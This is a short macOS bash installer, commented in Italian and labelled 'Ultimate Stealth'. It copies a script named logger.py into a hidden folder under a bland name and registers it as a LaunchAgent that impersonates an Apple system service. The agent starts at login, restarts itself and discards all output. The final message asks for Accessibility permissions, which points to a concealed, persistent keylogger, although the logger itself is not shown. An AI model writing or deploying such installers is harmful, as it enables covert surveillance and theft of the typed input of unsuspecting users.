#!/bin/bash

# --- CONFIG ---
SERVICE_NAME="com.apple.system.index"
INSTALL_DIR="$HOME/Library/Application Support/SystemIndex"
PLIST_PATH="$HOME/Library/LaunchAgents/$SERVICE_NAME.plist"

echo "[*] Inizio installazione Ultimate Stealth..."

# 1. Creazione directory
mkdir -p "$INSTALL_DIR"

# 2. Copia dei file
cp logger.py "$INSTALL_DIR/svc_core.py"
cp requirements.txt "$INSTALL_DIR/requirements.txt"
cp uninstall.sh "$INSTALL_DIR/uninstall.sh"

# 3. Installazione dipendenze (silenziosa)
pip3 install -r "$INSTALL_DIR/requirements.txt" --quiet

# 4. Creazione LaunchAgent (.plist)
cat <<EOF > "$PLIST_PATH"
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>$SERVICE_NAME</string>
    <key>ProgramArguments</key>
    <array>
        <string>/usr/bin/python3</string>
        <string>$INSTALL_DIR/svc_core.py</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
</dict>
</plist>
EOF

# 5. Caricamento servizio
launchctl unload "$PLIST_PATH" 2>/dev/null
launchctl load "$PLIST_PATH"

echo "[+] Installazione completata. Il servizio è attivo e persistente."
echo "[!] Ricorda di dare i permessi di Accessibilità al Terminale nelle impostazioni del Mac."

